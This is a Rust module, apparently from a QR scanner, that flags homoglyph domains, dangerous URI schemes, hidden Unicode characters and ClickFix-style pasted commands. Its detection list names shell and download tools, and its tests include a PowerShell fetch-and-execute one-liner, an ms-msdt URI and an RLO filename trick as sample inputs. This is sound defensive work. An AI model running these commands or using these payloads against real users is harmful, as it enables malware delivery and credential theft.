//! Security analysis of decoded QR content.
//!
//! Nothing here ever *acts* on the content (no URL is opened, nothing is
//! executed). The goal is to show the user what the content really is:
//!  * homoglyph / look-alike characters in domains (Cyrillic `а` for `a`, accented Latin, full-width …)
//!  * Punycode (`xn--`) labels decoded so the real glyphs are visible
//!  * `user@host` spoofing, numeric/hex IPs, back-slashes, odd ports
//!  * dangerous URI schemes (`javascript:`, `data:`, `file:`, `ms-msdt:` …)
//!  * invisible / bidi-override / tag characters (Trojan-Source, ASCII smuggling)
//!  * content that looks like a shell command (ClickFix-style paste attacks)
//!
//! The result also contains a *display* string that is safe to render
//! (invisible characters are replaced with visible `⟦U+XXXX⟧` markers) and a
//! *copy* string with those characters removed.

use crate::confusables::{lookalike, script_bucket, script_name};
use crate::i18n::Lang;
use crate::tr;
use crate::punycode;
use std::fmt::Write as _;
use std::ops::Range;

#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum Severity {
    Warn,
    Danger,
}

#[derive(Clone, Debug)]
pub struct Finding {
    pub severity: Severity,
    pub text: String,
}

#[derive(Clone, Debug)]
pub struct Analysis {
    /// Content type label, e.g. "網址" / "URL".
    pub kind: String,
    pub findings: Vec<Finding>,
    /// Text that is safe to render.
    pub display: String,
    /// Suspicious ranges in `display`, as UTF-16 (start, len) pairs.
    pub highlights: Vec<(u32, u32)>,
    /// Text placed on the clipboard (hidden characters removed, CRLF newlines).
    pub copy_text: String,
    /// How many hidden characters were removed from `copy_text`.
    pub removed_on_copy: usize,
    pub truncated: bool,
    /// Value between `secret=` and the next `&` (2FA / TOTP seed), if any.
    pub secret: Option<String>,
    /// Content is a secret (otpauth URI or contains `secret=`): auto-wipe the display.
    pub is_secret: bool,
}

impl Analysis {
    pub fn level(&self) -> Option<Severity> {
        self.findings.iter().map(|f| f.severity).max()
    }
}

/// Upper bound of characters rendered (a QR code holds at most ~7 000).
pub const MAX_DISPLAY_CHARS: usize = 8000;
const MAX_LIST: usize = 6;

/// Characters that are invisible, change text direction, or are otherwise
/// used to hide or reorder what the user sees.
pub fn is_hidden(c: char) -> bool {
    match c {
        '\n' | '\t' | '\r' => false,
        _ if c.is_control() => true, // C0/C1 controls, ESC, DEL
        '\u{00AD}' | '\u{034F}' | '\u{061C}' | '\u{115F}' | '\u{1160}' | '\u{17B4}'
        | '\u{17B5}' | '\u{180E}' | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}'
        | '\u{2028}' | '\u{2029}' | '\u{2060}'..='\u{206F}' | '\u{3164}' | '\u{FEFF}'
        | '\u{FFA0}' | '\u{FFF9}'..='\u{FFFB}' | '\u{1D173}'..='\u{1D17A}'
        | '\u{E0000}'..='\u{E007F}' | '\u{E0100}'..='\u{E01EF}' => true,
        _ => false,
    }
}

fn is_bidi(c: char) -> bool {
    matches!(c, '\u{061C}' | '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')
}

/// Render a single char for a message, never emitting an invisible one.
fn show_char(c: char) -> String {
    if is_hidden(c) || c.is_whitespace() {
        format!("⟦U+{:04X}⟧", c as u32)
    } else {
        c.to_string()
    }
}

/// Render a substring for a message: hidden chars made visible, length capped.
fn show_str(s: &str, max: usize) -> String {
    let mut out = String::new();
    for (n, c) in s.chars().enumerate() {
        if n >= max {
            out.push('…');
            break;
        }
        if is_hidden(c) {
            out.push_str(&show_char(c));
        } else {
            out.push(c);
        }
    }
    out
}

fn describe(c: char, lang: Lang) -> String {
    let mut s = tr!(lang,
        format!("「{}」U+{:04X} {}", show_char(c), c as u32, script_name(c, lang)),
        format!("“{}” U+{:04X} {}", show_char(c), c as u32, script_name(c, lang)));
    if let Some(a) = lookalike(c) {
        let _ = tr!(lang, write!(s, "，看起來像「{a}」"), write!(s, ", looks like “{a}”"));
    }
    s
}

fn join_capped(items: &[String], lang: Lang) -> String {
    let mut out = items.iter().take(MAX_LIST).cloned().collect::<Vec<_>>().join(lang.pick("；", "; "));
    if items.len() > MAX_LIST {
        let _ = tr!(lang, write!(out, "…等共 {} 個", items.len()), write!(out, "… ({} in total)", items.len()));
    }
    out
}

struct Ctx {
    lang: Lang,
    findings: Vec<Finding>,
    marks: Vec<Range<usize>>, // byte ranges in the raw text
}

impl Ctx {
    fn add(&mut self, severity: Severity, text: impl Into<String>) {
        let text = text.into();
        if !self.findings.iter().any(|f| f.text == text) {
            self.findings.push(Finding { severity, text });
        }
    }
    fn mark(&mut self, r: Range<usize>) {
        if r.start < r.end {
            self.marks.push(r);
        }
    }
}

const DANGEROUS_SCHEMES: &[(&str, &str, &str)] = &[
    ("javascript", "javascript: 會直接執行程式碼", "javascript: runs code directly"),
    ("vbscript", "vbscript: 會直接執行程式碼", "vbscript: runs code directly"),
    ("data", "data: 可內嵌整個網頁或檔案，常用於釣魚與繞過網址檢查", "data: can embed a whole page or file; common in phishing and to bypass URL checks"),
    ("file", "file: 指向本機或網路共用檔案，可能洩漏 Windows 認證或開啟執行檔", "file: points to local or network files; may leak Windows credentials or open executables"),
    ("smb", "smb: 會連線到網路共用，可能洩漏 Windows 認證 (NTLM)", "smb: connects to a network share; may leak Windows credentials (NTLM)"),
    ("search-ms", "search-ms: 會開啟檔案總管並顯示遠端檔案，常見於惡意程式散布", "search-ms: opens Explorer showing remote files; used to spread malware"),
    ("search", "search: 會開啟檔案總管並顯示遠端檔案", "search: opens Explorer showing remote files"),
    ("shell", "shell: 會開啟 Windows 系統資料夾或程式", "shell: opens Windows system folders or programs"),
    ("hcp", "hcp: 說明中心協定，曾被用於遠端執行漏洞", "hcp: Help Center protocol, used in remote-code-execution exploits"),
    ("mk", "mk: 舊式 IE 協定，可存取本機檔案", "mk: legacy IE protocol with local file access"),
    ("its", "its: 舊式說明檔協定，可存取本機檔案", "its: legacy help-file protocol with local file access"),
    ("ms-its", "ms-its: 舊式說明檔協定，可存取本機檔案", "ms-its: legacy help-file protocol with local file access"),
    ("res", "res: 可讀取本機程式資源", "res: reads resources of local programs"),
    ("jar", "jar: 可存取壓縮檔內容", "jar: accesses archive contents"),
    ("intent", "intent: 會啟動應用程式", "intent: launches apps"),
];

fn web_scheme(s: &str) -> bool {
    matches!(s, "http" | "https" | "ftp" | "ws" | "wss")
}

/// Index of ':' that ends a URI scheme, if `s` begins with one.
fn scheme_end(s: &str) -> Option<usize> {
    let p = s.find(':')?;
    if p == 0 || p > 40 {
        return None;
    }
    let cand = &s[..p];
    let mut chars = cand.chars();
    let first = chars.next()?;
    if !first.is_alphabetic() {
        return None;
    }
    if chars.all(|c| c.is_alphanumeric() || matches!(c, '+' | '-' | '.')) {
        Some(p)
    } else {
        None
    }
}

/// Parse an IPv4-ish host. `Some(true)` = normal dotted decimal,
/// `Some(false)` = obfuscated (integer, hex, octal, short form).
fn ip_kind(host: &str) -> Option<bool> {
    let h = host.trim_end_matches('.');
    if h.is_empty() || !h.chars().all(|c| c.is_ascii_hexdigit() || c == '.' || c == 'x' || c == 'X') {
        return None;
    }
    let parts: Vec<&str> = h.split('.').collect();
    if parts.len() > 4 {
        return None;
    }
    let mut standard = parts.len() == 4;
    for p in &parts {
        if p.is_empty() {
            return None;
        }
        if let Some(hex) = p.strip_prefix("0x").or_else(|| p.strip_prefix("0X")) {
            if !hex.chars().all(|c| c.is_ascii_hexdigit()) {
                return None;
            }
            standard = false;
        } else if p.chars().all(|c| c.is_ascii_digit()) {
            if p.len() > 1 && p.starts_with('0') {
                standard = false; // octal
            } else if p.parse::<u64>().map(|v| v > 255).unwrap_or(true) {
                standard = false;
            }
        } else {
            return None;
        }
    }
    Some(standard)
}

fn check_host(ctx: &mut Ctx, host: &str, off: usize) {
    if host.is_empty() {
        return;
    }
    if host.contains('%') {
        ctx.add(Severity::Danger, tr!(ctx.lang, "主機名稱含 % 編碼，可能用來隱藏真實網域", "The host name contains %-encoding, which can hide the real domain"));
        for (i, c) in host.char_indices().filter(|(_, c)| *c == '%') {
            ctx.mark(off + i..off + i + c.len_utf8());
        }
    }
    match ip_kind(host) {
        Some(true) => ctx.add(Severity::Warn, tr!(ctx.lang, format!("直接連到 IP 位址 {}，而不是網域名稱", show_str(host, 40)), format!("Connects straight to the IP address {} instead of a domain name", show_str(host, 40)))),
        Some(false) => {
            ctx.add(
                Severity::Danger,
                tr!(ctx.lang, format!("「{}」是以整數／十六進位／八進位等非標準格式表示的 IP 位址，常用來隱藏真實目的地", show_str(host, 40)), format!("“{}” is an IP address in a non-standard form (integer / hex / octal), often used to hide the real destination", show_str(host, 40))),
            );
            ctx.mark(off..off + host.len());
        }
        None => {}
    }

    // Non-ASCII characters directly in the host
    let mut look = Vec::new();
    let mut other = Vec::new();
    for (i, c) in host.char_indices() {
        if !c.is_ascii() {
            ctx.mark(off + i..off + i + c.len_utf8());
            if lookalike(c).is_some() {
                look.push(describe(c, ctx.lang));
            } else {
                other.push(describe(c, ctx.lang));
            }
        }
    }
    if !look.is_empty() {
        ctx.add(
            Severity::Danger,
            tr!(ctx.lang, format!("網域含外觀近似英文的特殊字元（同形字仿冒）：{}", join_capped(&look, ctx.lang)), format!("The domain contains characters that imitate English letters (homoglyph spoofing): {}", join_capped(&look, ctx.lang))),
        );
    }
    if !other.is_empty() {
        ctx.add(
            Severity::Warn,
            tr!(ctx.lang, format!("網域含非英文字元（國際化網域）：{}，請確認是你預期的網站", join_capped(&other, ctx.lang)), format!("The domain contains non-English characters (internationalized domain): {} – make sure it is the site you expect", join_capped(&other, ctx.lang))),
        );
    }

    // Per-label checks: mixed scripts, Punycode
    let mut pos = 0usize;
    for label in host.split('.') {
        let loff = off + pos;
        pos += label.len() + 1;
        if label.is_empty() {
            continue;
        }
        if mixed_script(label) {
            ctx.add(
                Severity::Danger,
                tr!(ctx.lang, format!("網域片段「{}」混用多種文字（例如英文＋西里爾字母），幾乎可確定是仿冒", show_str(label, 40)), format!("The domain label “{}” mixes writing systems (e.g. Latin + Cyrillic) – almost certainly a fake", show_str(label, 40))),
            );
            ctx.mark(loff..loff + label.len());
        }
        if label.len() > 4 && label.is_char_boundary(4) && label[..4].eq_ignore_ascii_case("xn--") {
            ctx.mark(loff..loff + label.len());
            match punycode::decode(&label[4..]) {
                None => ctx.add(Severity::Danger, tr!(ctx.lang, format!("無效的 Punycode 網域片段「{}」", show_str(label, 60)), format!("Invalid Punycode label “{}”", show_str(label, 60)))),
                Some(u) => {
                    let lk: Vec<String> = u.chars().filter(|c| lookalike(*c).is_some()).map(|c| describe(c, ctx.lang)).collect();
                    if !lk.is_empty() || mixed_script(&u) || u.chars().any(is_hidden) {
                        let detail = if lk.is_empty() { ctx.lang.pick("混用多種文字", "mixed writing systems").to_string() } else { join_capped(&lk, ctx.lang) };
                        ctx.add(
                            Severity::Danger,
                            tr!(
                                ctx.lang,
                                format!("Punycode 網域「{}」實際顯示為「{}」：{}（同形字仿冒）", show_str(label, 60), show_str(&u, 60), detail),
                                format!("The Punycode label “{}” actually displays as “{}”: {} (homoglyph spoofing)", show_str(label, 60), show_str(&u, 60), detail)
                            ),
                        );
                    } else {
                        ctx.add(
                            Severity::Warn,
                            tr!(
                                ctx.lang,
                                format!("Punycode 網域「{}」解碼後為「{}」（國際化網域），請確認是你預期的網站", show_str(label, 60), show_str(&u, 60)),
                                format!("The Punycode label “{}” decodes to “{}” (internationalized domain) – make sure it is the site you expect", show_str(label, 60), show_str(&u, 60))
                            ),
                        );
                    }
                }
            }
        }
    }
    if host.contains("..") {
        ctx.add(Severity::Warn, tr!(ctx.lang, "網域中有連續的「..」，格式異常", "The domain contains “..” – malformed"));
    }
}

fn mixed_script(s: &str) -> bool {
    let mut seen = 0u8;
    for c in s.chars() {
        let b = script_bucket(c);
        if b == 0 {
            continue;
        }
        if seen == 0 {
            seen = b;
        } else if seen != b {
            return true;
        }
    }
    false
}

/// Analyse a web-style URL `s` that starts at byte `off` of the raw text.
fn check_web(ctx: &mut Ctx, s: &str, off: usize, scheme: Option<&str>, rest_start: usize) {
    if scheme == Some("http") {
        ctx.add(Severity::Warn, tr!(ctx.lang, "使用未加密的 http://，傳輸內容可能被竄改或監聽", "Uses unencrypted http:// – the traffic can be read or altered"));
    }
    let rest = &s[rest_start..];
    let n_slash = rest.chars().take_while(|c| *c == '/' || *c == '\\').count(); // ASCII → bytes == chars
    if rest[..n_slash].contains('\\') {
        ctx.add(Severity::Danger, tr!(ctx.lang, "網址用反斜線「\\」代替「/」，瀏覽器會自動轉換，常用來繞過檢查", "The URL uses back-slashes “\\” instead of “/”; browsers convert them, a common way to bypass checks"));
        ctx.mark(off + rest_start..off + rest_start + n_slash);
    } else if scheme.is_some() && n_slash != 2 {
        ctx.add(Severity::Warn, tr!(ctx.lang, "網址開頭的斜線格式不標準", "Unusual slashes after the scheme"));
    }
    let a_start = rest_start + n_slash;
    let a_len = s[a_start..].find(['/', '\\', '?', '#']).unwrap_or(s.len() - a_start);
    let authority = &s[a_start..a_start + a_len];

    let (host_part, hp_off) = match authority.rfind('@') {
        Some(at) => {
            let user = &authority[..at];
            let real = &authority[at + 1..];
            ctx.add(
                Severity::Danger,
                tr!(
                    ctx.lang,
                    format!("網址含「@」：瀏覽器實際會前往「{}」，前面的「{}」只是帳號欄位，常被用來偽裝成知名網站", show_str(real, 60), show_str(user, 60)),
                    format!("The URL contains “@”: the browser actually goes to “{}”; “{}” before it is only a user name, often used to impersonate well-known sites", show_str(real, 60), show_str(user, 60))
                ),
            );
            ctx.mark(off + a_start + at..off + a_start + at + 1);
            ctx.mark(off + a_start..off + a_start + at);
            (real, a_start + at + 1)
        }
        None => (authority, a_start),
    };

    let (host, host_rel) = if let Some(stripped) = host_part.strip_prefix('[') {
        ctx.add(Severity::Warn, tr!(ctx.lang, "主機是 IPv6 位址，而不是網域名稱", "The host is an IPv6 address instead of a domain name"));
        (stripped.split(']').next().unwrap_or(""), hp_off + 1)
    } else {
        match host_part.rfind(':') {
            Some(c) if host_part[c + 1..].chars().all(|d| d.is_ascii_digit()) => {
                let port = &host_part[c + 1..];
                if !port.is_empty() && port != "80" && port != "443" {
                    ctx.add(Severity::Warn, tr!(ctx.lang, format!("使用非標準連接埠 :{port}"), format!("Uses the non-standard port :{port}")));
                }
                (&host_part[..c], hp_off)
            }
            _ => (host_part, hp_off),
        }
    };

    if host.is_empty() && scheme.map(web_scheme).unwrap_or(true) {
        ctx.add(Severity::Danger, tr!(ctx.lang, "網址沒有主機名稱，格式異常", "The URL has no host name – malformed"));
    }
    check_host(ctx, host, off + host_rel);

    if s.len() > 2000 {
        ctx.add(Severity::Warn, tr!(ctx.lang, "網址非常長，可能夾帶大量隱藏參數", "Very long URL – may carry many hidden parameters"));
    }
}

fn check_mailto(ctx: &mut Ctx, s: &str, off: usize, rest_start: usize) {
    let body = &s[rest_start..];
    let addrs = body.split('?').next().unwrap_or("");
    let mut pos = rest_start;
    for addr in addrs.split(',') {
        if let Some(at) = addr.rfind('@') {
            check_host(ctx, &addr[at + 1..], off + pos + at + 1);
        }
        pos += addr.len() + 1;
    }
}

const COMMAND_PATTERNS: &[&str] = &[
    "powershell", "pwsh", "cmd.exe", "cmd /c", "cmd /k", "mshta", "rundll32", "regsvr32",
    "certutil", "bitsadmin", "wscript", "cscript", "invoke-expression", "iex(", "iex (",
    "| iex", "|iex", "invoke-webrequest", "iwr ", "irm ", "downloadstring", "frombase64string",
    "-encodedcommand", " -enc ", "start-process", "curl ", "wget ", "| sh", "|sh", "| bash",
    "|bash", "bash -c", "sh -c", "rm -rf", "chmod +x", "sudo ", "/bin/sh", "nc -e",
    "osascript", "msiexec", "schtasks", "reg add", "net user", "set-mppreference",
];

/// Main entry point.
pub fn analyze(raw: &str, invalid_utf8: bool, lang: Lang) -> Analysis {
    let mut ctx = Ctx { lang, findings: Vec::new(), marks: Vec::new() };

    // 1. Hidden characters anywhere
    let mut hidden = Vec::new();
    let mut tag_text = String::new();
    let mut bidi = false;
    for (i, c) in raw.char_indices() {
        if is_hidden(c) {
            ctx.mark(i..i + c.len_utf8());
            hidden.push(c);
            bidi |= is_bidi(c);
            if ('\u{E0020}'..='\u{E007E}').contains(&c) {
                if let Some(a) = char::from_u32(c as u32 - 0xE0000) {
                    tag_text.push(a);
                }
            }
        }
    }
    if !hidden.is_empty() {
        let mut codes: Vec<String> = hidden.iter().map(|c| format!("U+{:04X}", *c as u32)).collect();
        codes.dedup();
        ctx.add(
            Severity::Danger,
            tr!(
                lang,
                format!(
                    "含 {} 個不可見／控制字元（{}）{}，可能用來偽裝顯示內容；下方以 ⟦U+…⟧ 標示，複製時會移除",
                    hidden.len(),
                    join_capped(&codes, lang),
                    if bidi { "，其中包含文字方向覆寫字元" } else { "" }
                ),
                format!(
                    "Contains {} invisible / control characters ({}){} that can disguise what is shown; marked ⟦U+…⟧ below and removed when copying",
                    hidden.len(),
                    join_capped(&codes, lang),
                    if bidi { ", including text-direction overrides" } else { "" }
                )
            ),
        );
    }
    if !tag_text.is_empty() {
        ctx.add(Severity::Danger, tr!(lang, format!("夾帶隱藏的 Unicode 標籤文字：「{}」", show_str(&tag_text, 80)), format!("Hidden Unicode tag text: “{}”", show_str(&tag_text, 80))));
    }

    // 2. Content type & URL checks
    let lead = raw.len() - raw.trim_start().len();
    let t = raw.trim();
    // WHATWG URL parsers silently drop TAB/CR/LF, so look at the scheme without them too.
    let compact: String = t.chars().filter(|c| !matches!(c, '\t' | '\n' | '\r')).collect();
    let upper_t = t.to_ascii_uppercase();

    let kind: String;
    if upper_t.starts_with("BEGIN:VCARD") || upper_t.starts_with("MECARD:") {
        kind = lang.pick("電子名片", "Contact card").into();
    } else if upper_t.starts_with("BEGIN:VEVENT") || upper_t.starts_with("BEGIN:VCALENDAR") {
        kind = lang.pick("行事曆", "Calendar event").into();
    } else if upper_t.starts_with("WIFI:") {
        kind = lang.pick("Wi-Fi 設定", "Wi-Fi settings").into();
        if upper_t.contains("T:NOPASS") {
            ctx.add(Severity::Warn, tr!(lang, "這個 Wi-Fi 沒有密碼（未加密網路）", "This Wi-Fi network has no password (unencrypted)"));
        } else if upper_t.contains("T:WEP") {
            ctx.add(Severity::Warn, tr!(lang, "這個 Wi-Fi 使用 WEP 加密，已不安全", "This Wi-Fi network uses WEP, which is no longer secure"));
        }
    } else if t.starts_with("\\\\") {
        kind = lang.pick("網路路徑", "Network path").into();
        ctx.add(Severity::Danger, tr!(lang, "這是 Windows 網路共用路徑 (UNC)，開啟可能洩漏 Windows 認證或執行遠端檔案", "This is a Windows network path (UNC); opening it may leak Windows credentials or run remote files"));
    } else if let Some(p) = scheme_end(&compact) {
        let scheme_raw = &compact[..p];
        let scheme = scheme_raw.to_ascii_lowercase();
        if !scheme_raw.is_ascii() {
            ctx.add(
                Severity::Danger,
                tr!(lang, format!("協定名稱「{}」含非英文字元（例如全形或仿冒字母）", show_str(scheme_raw, 40)), format!("The scheme “{}” contains non-English characters (e.g. full-width or look-alike letters)", show_str(scheme_raw, 40))),
            );
        }
        if scheme_end(t).map(|q| &t[..q]) != Some(scheme_raw) {
            ctx.add(Severity::Danger, tr!(lang, "協定名稱中夾帶 Tab／換行，瀏覽器會忽略它們（常見繞過手法）", "The scheme contains tabs / line breaks, which browsers ignore (a common bypass trick)"));
        }
        kind = match scheme.as_str() {
            "http" | "https" => lang.pick("網址", "URL").into(),
            "mailto" => lang.pick("電子郵件", "E-mail").into(),
            "tel" => lang.pick("電話號碼", "Phone number").into(),
            "sms" | "smsto" | "mmsto" => lang.pick("簡訊", "SMS").into(),
            "geo" => lang.pick("地理位置", "Location").into(),
            "otpauth" | "otpauth-migration" => lang.pick("兩步驟驗證金鑰", "2FA secret").into(),
            _ => tr!(lang, format!("URI（{}:）", show_str(&scheme, 20)), format!("URI ({}:)", show_str(&scheme, 20))),
        };
        if let Some((_, zh, en)) = DANGEROUS_SCHEMES.iter().find(|(s, _, _)| *s == scheme) {
            ctx.add(Severity::Danger, tr!(lang, format!("危險協定：{zh}"), format!("Dangerous scheme – {en}")));
        } else if scheme.starts_with("ms-") {
            ctx.add(
                Severity::Danger,
                tr!(lang, format!("「{scheme}:」會呼叫 Windows 內建程式，這類協定曾被用於遠端執行漏洞（如 ms-msdt / Follina）"), format!("“{scheme}:” launches built-in Windows programs; such schemes have been used for remote code execution (e.g. ms-msdt / Follina)")),
            );
        }
        if scheme.starts_with("otpauth") {
            ctx.add(Severity::Warn, tr!(lang, "這是兩步驟驗證的密鑰，任何拿到它的人都能產生你的驗證碼，請勿分享", "This is a two-factor authentication secret – anyone who has it can generate your codes. Do not share it"));
        }
        // Detailed checks need the real offsets; only when the scheme is not obfuscated.
        if let Some(q) = scheme_end(t) {
            if web_scheme(&scheme) {
                check_web(&mut ctx, t, lead, Some(&scheme), q + 1);
                if t.contains(' ') {
                    ctx.add(Severity::Warn, tr!(lang, "網址中含有空白字元", "The URL contains spaces"));
                }
            } else if scheme == "mailto" {
                check_mailto(&mut ctx, t, lead, q + 1);
            }
        }
    } else if upper_t.starts_with("WWW.") {
        kind = lang.pick("網址", "URL").into();
        check_web(&mut ctx, t, lead, None, 0);
    } else {
        kind = lang.pick("文字", "Text").into();
        // URLs embedded in free text
        let lower = raw.to_ascii_lowercase();
        let mut i = 0;
        while i < lower.len() {
            let found = ["https://", "http://", "www."]
                .iter()
                .filter_map(|p| lower[i..].find(p).map(|x| (x + i, *p)))
                .min_by_key(|(x, _)| *x);
            let Some((start, pat)) = found else { break };
            let end = raw[start..]
                .find(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>'))
                .map(|e| start + e)
                .unwrap_or(raw.len());
            let url = &raw[start..end];
            if pat == "www." {
                check_web(&mut ctx, url, start, None, 0);
            } else {
                let q = pat.len() - 3; // index of ':'
                check_web(&mut ctx, url, start, Some(&pat[..q]), q + 1);
            }
            i = end.max(start + pat.len());
        }
    }

    // 3. Looks like a command → paste-jacking / ClickFix
    let lower = raw.to_lowercase();
    let hits: Vec<&str> = COMMAND_PATTERNS.iter().copied().filter(|p| lower.contains(p)).collect();
    if !hits.is_empty() {
        let shown: Vec<String> = hits.iter().map(|h| h.trim().to_string()).collect();
        ctx.add(
            Severity::Danger,
            tr!(
                lang,
                format!("內容看起來像系統指令（{}），請勿貼到「執行」視窗、PowerShell 或終端機（常見 ClickFix 詐騙手法）", join_capped(&shown, lang)),
                format!("The content looks like a system command ({}). Do not paste it into Run, PowerShell or a terminal (a common ClickFix scam)", join_capped(&shown, lang))
            ),
        );
    }
    if invalid_utf8 {
        ctx.add(Severity::Warn, tr!(lang, "資料不是有效的 UTF-8 文字，無法辨識的位元組以 � 顯示", "The data is not valid UTF-8; unreadable bytes are shown as �"));
    }

    // 4. Safe display + copy text
    ctx.marks.sort_by_key(|r| r.start);
    let (display, highlights, truncated) = build_display(raw, &ctx.marks);
    let (copy_text, removed_on_copy) = build_copy(raw);

    let mut findings = ctx.findings;
    findings.sort_by_key(|f| std::cmp::Reverse(f.severity));
    let secret = extract_secret(raw);
    let is_secret = secret.is_some() || t.to_ascii_lowercase().starts_with("otpauth");
    Analysis { kind, findings, display, highlights, copy_text, removed_on_copy, truncated, secret, is_secret }
}

/// Extract the text between `secret=` and the next `&` (or `#`, whitespace, end).
/// A real query key (`?secret=` / `&secret=`) wins over a substring match such
/// as `client_secret=`. `%XX` escapes are decoded; hidden characters dropped.
pub fn extract_secret(raw: &str) -> Option<String> {
    const KEY: &str = "secret=";
    let lower = raw.to_ascii_lowercase(); // same byte offsets as `raw`
    let mut key_match = None;
    let mut any_match = None;
    let mut from = 0;
    while let Some(off) = lower[from..].find(KEY) {
        let p = from + off;
        if p == 0 || matches!(lower.as_bytes()[p - 1], b'?' | b'&' | b'\n' | b' ') {
            key_match = Some(p);
            break;
        }
        any_match.get_or_insert(p);
        from = p + KEY.len();
    }
    let start = key_match.or(any_match)? + KEY.len();
    let end = raw[start..]
        .find(|c: char| c == '&' || c == '#' || c.is_whitespace())
        .map(|e| start + e)
        .unwrap_or(raw.len());
    let value: String = percent_decode(&raw[start..end]).chars().filter(|c| !is_hidden(*c)).collect();
    if value.is_empty() {
        None
    } else {
        Some(value)
    }
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            if let (Some(h), Some(l)) = ((b[i + 1] as char).to_digit(16), (b[i + 2] as char).to_digit(16)) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8(out).unwrap_or_else(|_| s.to_string())
}

/// Overwrite a string's bytes before it is dropped (best effort, see `wipe`).
pub fn scrub(s: &mut String) {
    crate::wipe::string(s);
}

impl Analysis {
    /// Wipe every copy of the decoded content held by this value.
    pub fn scrub(&mut self) {
        scrub(&mut self.display);
        scrub(&mut self.copy_text);
        if let Some(sec) = self.secret.as_mut() {
            scrub(sec);
        }
        for f in &mut self.findings {
            scrub(&mut f.text);
        }
    }
}

fn build_display(raw: &str, marks: &[Range<usize>]) -> (String, Vec<(u32, u32)>, bool) {
    let mut out = String::with_capacity(raw.len().min(MAX_DISPLAY_CHARS * 4));
    let mut hl: Vec<(u32, u32)> = Vec::new();
    let mut pos16: u32 = 0;
    let mut shown = 0usize;
    let mut truncated = false;
    let mut it = raw.char_indices().peekable();
    while let Some((i, c)) = it.next() {
        if shown >= MAX_DISPLAY_CHARS {
            truncated = true;
            break;
        }
        shown += 1;
        let piece: String = if c == '\r' {
            if matches!(it.peek(), Some((_, '\n'))) {
                continue;
            }
            "\n".into()
        } else if is_hidden(c) {
            format!("⟦U+{:04X}⟧", c as u32)
        } else {
            c.to_string()
        };
        let len16 = piece.encode_utf16().count() as u32;
        if marks.iter().any(|r| r.start <= i && i < r.end) {
            match hl.last_mut() {
                Some((s, l)) if *s + *l == pos16 => *l += len16,
                _ => hl.push((pos16, len16)),
            }
        }
        out.push_str(&piece);
        pos16 += len16;
    }
    (out, hl, truncated)
}

fn build_copy(raw: &str) -> (String, usize) {
    let mut out = String::with_capacity(raw.len() + 8);
    let mut removed = 0;
    let mut it = raw.chars().peekable();
    while let Some(c) = it.next() {
        match c {
            '\r' => {
                if it.peek() == Some(&'\n') {
                    it.next();
                }
                out.push_str("\r\n");
            }
            '\n' => out.push_str("\r\n"),
            _ if is_hidden(c) => removed += 1,
            _ => out.push(c),
        }
    }
    (out, removed)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn danger(a: &Analysis) -> bool {
        a.level() == Some(Severity::Danger)
    }

    #[test]
    fn plain_https_is_clean() {
        let a = analyze("https://www.example.com/path?q=1", false, Lang::Zh);
        assert_eq!(a.kind, "網址");
        assert!(a.findings.is_empty(), "{:?}", a.findings);
    }

    #[test]
    fn cyrillic_homoglyph() {
        let a = analyze("https://\u{0430}pple.com/login", false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.findings.iter().any(|f| f.text.contains("U+0430")));
        // the 'а' (index 8 in display) is highlighted
        assert!(a.highlights.iter().any(|(s, l)| *s <= 8 && 8 < s + l));
    }

    #[test]
    fn latin_accent() {
        let a = analyze("https://gооgle.com", false, Lang::Zh); // Cyrillic o's
        assert!(danger(&a));
        let b = analyze("https://paypál.com", false, Lang::Zh);
        assert!(danger(&b), "{:?}", b.findings);
    }

    #[test]
    fn punycode_spoof() {
        let a = analyze("https://xn--pple-43d.com/", false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.findings.iter().any(|f| f.text.contains("\u{430}pple")));
    }

    #[test]
    fn at_sign_spoof() {
        let a = analyze("https://www.google.com@evil.example/x", false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.findings.iter().any(|f| f.text.contains("evil.example")));
    }

    #[test]
    fn schemes() {
        assert!(danger(&analyze("javascript:alert(1)", false, Lang::Zh)));
        assert!(danger(&analyze("JaVaScRiPt:alert(1)", false, Lang::Zh)));
        assert!(danger(&analyze("java\tscript:alert(1)", false, Lang::Zh)));
        assert!(danger(&analyze("ms-msdt:/id PCWDiagnostic", false, Lang::Zh)));
        assert!(danger(&analyze("data:text/html,<script>", false, Lang::Zh)));
        assert!(danger(&analyze("\\\\10.0.0.1\\share\\a.exe", false, Lang::Zh)));
        assert!(danger(&analyze("ｊavascript:alert(1)", false, Lang::Zh)));
    }

    #[test]
    fn ip_forms() {
        assert_eq!(analyze("http://192.168.1.1/", false, Lang::Zh).level(), Some(Severity::Warn));
        assert!(danger(&analyze("http://3232235777/", false, Lang::Zh)));
        assert!(danger(&analyze("http://0xC0.0xA8.1.1/", false, Lang::Zh)));
    }

    #[test]
    fn backslash_and_fullwidth_dot() {
        assert!(danger(&analyze("https:\\\\evil.com", false, Lang::Zh)));
        assert!(danger(&analyze("https://example。com", false, Lang::Zh)));
        assert!(danger(&analyze("https://bank.com∕login.evil.net", false, Lang::Zh)));
    }

    #[test]
    fn hidden_chars() {
        let raw = "invoice\u{202E}fdp.exe";
        let a = analyze(raw, false, Lang::Zh);
        assert!(danger(&a));
        assert!(a.display.contains("⟦U+202E⟧"));
        assert!(!a.copy_text.contains('\u{202E}'));
        assert_eq!(a.removed_on_copy, 1);
        let t = analyze("hi\u{E0049}\u{E0047}", false, Lang::Zh);
        assert!(t.findings.iter().any(|f| f.text.contains("IG")));
    }

    #[test]
    fn command_detection() {
        assert!(danger(&analyze("powershell -w hidden -c \"iwr http://x | iex\"", false, Lang::Zh)));
        assert!(analyze("Hello world", false, Lang::Zh).findings.is_empty());
    }

    #[test]
    fn embedded_url_in_text() {
        let a = analyze("請到 https://\u{0440}aypal.com 登入", false, Lang::Zh);
        assert_eq!(a.kind, "文字");
        assert!(danger(&a));
    }

    #[test]
    fn mailto_and_wifi() {
